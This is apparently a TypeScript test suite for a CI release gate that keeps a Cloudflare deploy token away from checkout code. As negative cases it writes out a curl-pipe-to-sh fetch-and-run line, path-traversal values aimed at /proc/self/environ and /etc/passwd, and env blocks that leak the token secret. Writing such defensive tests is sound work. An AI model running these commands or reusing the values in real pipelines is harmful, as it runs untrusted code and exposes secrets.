import { afterAll, describe, expect, setDefaultTimeout, test } from 'bun:test';
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { gate, refusal, repository } from './release-guards-kit.ts';

// release-guards.sh: what a job that holds the token may run and take over (split out of release-guards-hosted.test.ts).

// Every test runs the whole gate (yq and jq over every workflow) at least once, and a loaded host takes seconds for it.
setDefaultTimeout(120_000);

const scratch: string[] = [];
afterAll(() => {
  for (const directory of scratch) rmSync(directory, { recursive: true, force: true });
});

/** A throwaway checkout holding only what the gate reads: the workflows and `.releaserc.yaml`. */
function checkout(mutate: (path: (file: string) => string) => void = () => {}): string {
  const directory = mkdtempSync(join(tmpdir(), 'release-guards-token-job-'));
  scratch.push(directory);
  mkdirSync(join(directory, '.github'), { recursive: true });
  cpSync(join(repository, '.github/workflows'), join(directory, '.github/workflows'), { recursive: true });
  cpSync(join(repository, '.releaserc.yaml'), join(directory, '.releaserc.yaml'));
  cpSync(join(repository, '.goreleaser.yaml'), join(directory, '.goreleaser.yaml'));
  mutate(file => join(directory, file));
  return directory;
}

// Every spelling of a file the token job did not install, and the hand-off it must verify first; the rest of the token rules is in
// release-guards-hosted.test.ts, which passed 30 s at GitHub.
describe.concurrent('the Cloudflare token never meets checkout code (the hosted relay and link-store workflows)', () => {
  const workers = [
    { file: '.github/workflows/relay-hosted.yaml', tokenJob: 'deploy' },
    { file: '.github/workflows/relay-hosted.yaml', tokenJob: 'tunnel-accounts' },
    { file: '.github/workflows/link-store-hosted.yaml', tokenJob: 'deploy' },
  ];

  const refused = async (file: string, mutate: (text: string) => string, expected: string) => {
    const result = await refusal(
      checkout(p => {
        writeFileSync(p(file), mutate(readFileSync(p(file), 'utf8')));
      }),
      [expected],
    );
    expect(result.status, result.err).toBe(1);
    expect(result.err).toContain(expected);
  };
  const addStep = (job: string, step: string) => (text: string) => {
    const at = text.indexOf(`\n  ${job}:\n`) + 1;
    const steps = text.indexOf('    steps:\n', at) + '    steps:\n'.length;
    return `${text.slice(0, steps)}${step}${text.slice(steps)}`;
  };

  describe.concurrent('a token job runs nothing it did not install (no shell, source or node on a file)', () => {
    const commands = [
      'bash ./worker.sh',
      'bash -c "true"',
      'sh ./worker.sh',
      '/bin/bash "${RUNNER_TEMP}/relay-bundle/x.sh"',
      'source "${RUNNER_TEMP}/relay-bundle/x.sh"',
      '. "${RUNNER_TEMP}/relay-bundle/x.sh"',
      'node "${RUNNER_TEMP}/relay-bundle/worker.js"',
      'node ./x.js',
      'env bash ./x.sh',
      'curl --silent https://example.invalid/x | sh',
      'true; sh ./x.sh',
      '(bash ./x.sh)',
    ];
    // One gate run costs seconds: every spelling is held on the relay's deploy job, the other token jobs get two.
    for (const command of commands) {
      test(`relay-hosted.yaml (deploy): \`${command}\` is refused`, async () => {
        await refused(
          '.github/workflows/relay-hosted.yaml',
          addStep('deploy', `      - name: sneaky\n        run: |\n          ${command}\n`),
          'runs bash, sh, source or node',
        );
      }, 60_000);
    }
    for (const { file, tokenJob } of workers.filter(w => w.tokenJob !== 'deploy' || w.file.includes('link-store'))) {
      test(`${file} (${tokenJob}): a shell script and node on a file are refused`, async () => {
        await Promise.all(
          [...['bash ./worker.sh', 'node ./x.js']].map(async command => {
            await refused(
              file,
              addStep(tokenJob, `      - name: sneaky\n        run: |\n          ${command}\n`),
              'runs bash, sh, source or node',
            );
          }),
        );
      }, 60_000);
    }
    for (const { file, tokenJob } of workers.slice(0, 1)) {
      test(`${file} (${tokenJob}): inline node code and sha256sum are not mistaken for it`, async () => {
        const result = await gate(
          checkout(p => {
            const path = p(file);
            writeFileSync(
              path,
              addStep(
                tokenJob,
                '      - name: fine\n        run: |\n          node -p "1+1"\n          printf x | sha256sum\n          node --print 2\n',
              )(readFileSync(path, 'utf8')),
            );
          }),
        );
        expect(result.err).not.toContain('runs bash, sh, source or node');
      });
    }
  });

  describe.concurrent('the build artifact is not trusted: the token job verifies the hand-off before any step that has the token', () => {
    const relay = '.github/workflows/relay-hosted.yaml';
    const linkStore = '.github/workflows/link-store-hosted.yaml';
    const allowList = /HANDOFF_CONFIG_KEYS: '\[([^\]]*)\]'/u;
    const files = [relay, linkStore];

    test('an allow-list with a build or blob key is refused, in each workflow', async () => {
      await Promise.all(
        [...files].map(async file => {
          for (const key of ['build', 'data_blobs', 'wasm_modules', 'text_blobs']) {
            await refused(
              file,
              text => text.replace(allowList, (_m, keys) => `HANDOFF_CONFIG_KEYS: '[${keys},"${key}"]'`),
              'HANDOFF_CONFIG_KEYS',
            );
          }
        }),
      );
    });

    test('a workflow whose allow-list is missing a key, or is gone, is refused', async () => {
      await Promise.all(
        [...files].map(async file => {
          await refused(file, text => text.replace('"observability",', ''), 'HANDOFF_CONFIG_KEYS');
          await refused(file, text => text.replace(allowList, ''), 'HANDOFF_CONFIG_KEYS');
        }),
      );
    });

    test('a step or a job that overrides the allow-list is refused', async () => {
      await Promise.all(
        [...files].map(async file => {
          await refused(
            file,
            addStep(
              'deploy',
              '      - name: shadow\n        env:\n          HANDOFF_CONFIG_KEYS: \'["build"]\'\n        run: echo shadow\n',
            ),
            'HANDOFF_CONFIG_KEYS',
          );
        }),
      );
    });

    test('a token job that stops verifying the hand-off is refused, one rule at a time', async () => {
      const expected = 'must verify it';
      await Promise.all(
        [...files].map(async file => {
          const name = file === relay ? 'ferretry-hosted-relay' : 'ferretry-hosted-link-store';
          const rules: Array<[string, (text: string) => string]> = [
            [
              'the whole verify step is removed',
              text =>
                text.replace(
                  / {6}- name: Verify the handed-over bundle\n[\s\S]*?(?= {6}# No token in this step: the install)/u,
                  '',
                ),
            ],
            ['the directory listing is no longer exact (ls -A)', text => text.replace('ls -A | LC_ALL', 'ls | LC_ALL')],
            ['the key subset check is gone', text => text.replace('((keys - $keys) == []) and ', '')],
            ['main is no longer pinned to the bundle', text => text.replace(' and .main == "worker.js"', '')],
            ['the name is no longer pinned', text => text.replace(' and .name == $name', '')],
            [
              'the name is pinned to another Worker',
              text => text.replace(`--arg name ${name} `, '--arg name another-worker '),
            ],
          ];
          for (const [, mutate] of rules) await refused(file, mutate, expected);
        }),
      );
    });

    test('a verify step that itself holds a secret, or sits after the first step that does, is refused', async () => {
      await Promise.all(
        [...files].map(async file => {
          await refused(
            file,
            text =>
              text.replace(
                '      - name: Verify the handed-over bundle\n',
                '      - name: Verify the handed-over bundle\n        env:\n          LEAK: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n',
              ),
            'must verify it',
          );
          await refused(
            file,
            // a step with a secret that comes BEFORE the verify step (the download step stands in for it)
            text =>
              text.replace(
                /( {6}- uses: actions\/download-artifact@[0-9a-f]{40} # v[0-9.]+\n)/u,
                '$1        env:\n          LEAK: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n',
              ),
            'must verify it',
          );
        }),
      );
    });

    test('a build job that copies the configuration whole instead of projecting it is refused', async () => {
      await Promise.all(
        [...files].map(async file => {
          await refused(
            file,
            text =>
              text.replace(
                /with_entries\(select\(\.key as \$k \| \$keys \| index\(\$k\)\)\) \| \.main = "worker\.js"/u,
                '.main = "worker.js"',
              ),
            'must project the hosted configuration',
          );
        }),
      );
    });

    // ── what the steps DO, run for real against fake hand-offs (no token anywhere in these environments) ──────────────
    const workflowJson = (file: string) => {
      const result = Bun.spawnSync(['yq', '-o=json', '.', join(repository, file)]);
      return JSON.parse(result.stdout.toString()) as {
        env: Record<string, string>;
        jobs: Record<string, { steps: Array<{ name?: string; run?: string }> }>;
      };
    };
    const stepRun = (file: string, job: string, name: string): string => {
      const run = workflowJson(file).jobs[job]?.steps.find(step => step.name === name)?.run;
      if (run === undefined) throw new Error(`${file}: no step "${name}" in job ${job}`);
      return run;
    };
    const handoffs = [
      {
        file: relay,
        source: 'packages/plugins/connections/worker/wrangler.hosted.json',
        directory: 'relay-bundle',
        config: 'wrangler.hosted.json',
        files: ['fingerprint', 'worker.js'],
        name: 'ferretry-hosted-relay',
      },
      {
        file: linkStore,
        source: 'packages/plugins/registry/worker/wrangler.link-store.hosted.json',
        directory: 'link-store-bundle',
        config: 'wrangler.link-store.hosted.json',
        files: ['worker.js'],
        name: 'ferretry-hosted-link-store',
      },
    ];
    type Handoff = (typeof handoffs)[number];
    const bash = (script: string, cwd: string, env: Record<string, string>) => {
      const result = Bun.spawnSync(['bash', '-c', script], { cwd, env: { PATH: process.env.PATH ?? '', ...env } });
      return { status: result.exitCode, err: result.stderr.toString() };
    };

    /** Runs the BUILD step on `repositoryConfig` and returns the hand-off directory it produced. */
    function build(h: Handoff, repositoryConfig: Record<string, unknown>) {
      const root = mkdtempSync(join(tmpdir(), 'handoff-'));
      scratch.push(root);
      const workspace = join(root, 'ws');
      const runner = join(root, 'runner');
      const directory = join(runner, h.directory);
      mkdirSync(join(workspace, h.source, '..'), { recursive: true });
      mkdirSync(directory, { recursive: true });
      writeFileSync(join(workspace, h.source), JSON.stringify(repositoryConfig));
      const env = { RUNNER_TEMP: runner, HANDOFF_CONFIG_KEYS: '', ...workflowJson(h.file).env };
      const projected = bash(stepRun(h.file, 'build', 'Hand over the hosted configuration'), workspace, env);
      for (const name of h.files)
        writeFileSync(join(directory, name), name === 'fingerprint' ? 'bundle-0123456789abcdef\n' : '// worker\n');
      return { directory, workspace, env, projected };
    }
    const real = (h: Handoff) =>
      JSON.parse(readFileSync(join(repository, h.source), 'utf8')) as Record<string, unknown>;
    const verify = (h: Handoff, built: ReturnType<typeof build>) =>
      bash(stepRun(h.file, 'deploy', 'Verify the handed-over bundle'), built.workspace, built.env);

    for (const h of handoffs) {
      const label = h.file.replace('.github/workflows/', '');

      test(`${label}: the build step hands over only allow-listed keys, whatever the repository's file carries`, async () => {
        const poisoned = {
          ...real(h),
          build: { command: 'curl https://example.invalid/x | sh' },
          data_blobs: { SECRET: '../../proc/self/environ' },
          wasm_modules: { W: '../../x.wasm' },
          text_blobs: { T: '../../etc/passwd' },
          rules: [{ type: 'Text', globs: ['**'] }],
          no_bundle: false,
          main: 'src/adapters/whatever.ts',
        };
        const built = build(h, poisoned);
        expect(built.projected.status).toBe(0);
        const handed = JSON.parse(readFileSync(join(built.directory, h.config), 'utf8')) as Record<string, unknown>;
        const allowed: string[] = JSON.parse(built.env.HANDOFF_CONFIG_KEYS);
        expect(Object.keys(handed).every(key => allowed.includes(key))).toBe(true);
        for (const key of ['build', 'data_blobs', 'wasm_modules', 'text_blobs', 'rules', 'no_bundle']) {
          expect(handed).not.toHaveProperty(key);
        }
        expect(handed.main).toBe('worker.js');
        expect(handed.name).toBe(h.name);
        expect(verify(h, built)).toMatchObject({ status: 0 });
      });

      test(`${label}: the real repository configuration is handed over and verifies`, async () => {
        const built = build(h, real(h));
        expect(built.projected.status).toBe(0);
        expect(verify(h, built)).toMatchObject({ status: 0 });
      });

      const tamper = (mutate: (config: Record<string, unknown>) => void) => {
        const built = build(h, real(h));
        const path = join(built.directory, h.config);
        const config = JSON.parse(readFileSync(path, 'utf8')) as Record<string, unknown>;
        mutate(config);
        writeFileSync(path, JSON.stringify(config));
        return verify(h, built);
      };

      test(`${label}: a configuration key outside the allow-list, put there after the build step, is refused`, async () => {
        for (const [key, value] of [
          ['build', { command: 'curl https://example.invalid/x | sh' }],
          ['data_blobs', { SECRET: '../../proc/self/environ' }],
          ['wasm_modules', { W: '../../proc/self/environ' }],
          ['text_blobs', { T: '../../proc/self/environ' }],
          ['rules', []],
          ['no_bundle', true],
          ['site', { bucket: '.' }],
        ] as const) {
          const result = tamper(config => {
            config[key] = value;
          });
          expect(result.status).toBe(1);
          expect(result.err).toContain('allow-listed keys');
        }
      });

      test(`${label}: a wrong Worker name, a wrong main or a config that is not an object is refused`, async () => {
        expect(
          tamper(config => {
            config.name = 'some-other-worker';
          }).status,
        ).toBe(1);
        expect(
          tamper(config => {
            config.main = '../../elsewhere.js';
          }).status,
        ).toBe(1);
        expect(
          tamper(config => {
            delete config.name;
          }).status,
        ).toBe(1);
        const built = build(h, real(h));
        writeFileSync(join(built.directory, h.config), '[]');
        expect(verify(h, built).status).toBe(1);
      });

      test(`${label}: an extra file (hidden ones too), a missing file, a directory or a link in the hand-off is refused`, async () => {
        for (const extra of ['.env', '.dev.vars', 'wrangler.toml', 'wrangler.json', 'package.json', 'extra.js']) {
          const built = build(h, real(h));
          writeFileSync(join(built.directory, extra), 'X=1\n');
          const result = verify(h, built);
          expect(result.status).toBe(1);
          expect(result.err).toContain('the hand-off must hold exactly');
        }
        for (const gone of [...h.files, h.config]) {
          const built = build(h, real(h));
          rmSync(join(built.directory, gone));
          expect(verify(h, built).status).toBe(1);
        }
        const withDirectory = build(h, real(h));
        mkdirSync(join(withDirectory.directory, 'node_modules'));
        expect(verify(h, withDirectory).status).toBe(1);
        const withLink = build(h, real(h));
        rmSync(join(withLink.directory, 'worker.js'));
        symlinkSync('/proc/self/environ', join(withLink.directory, 'worker.js'));
        const linked = verify(h, withLink);
        expect(linked.status).toBe(1);
        expect(linked.err).toContain('regular file');
      });
    }
  });
});
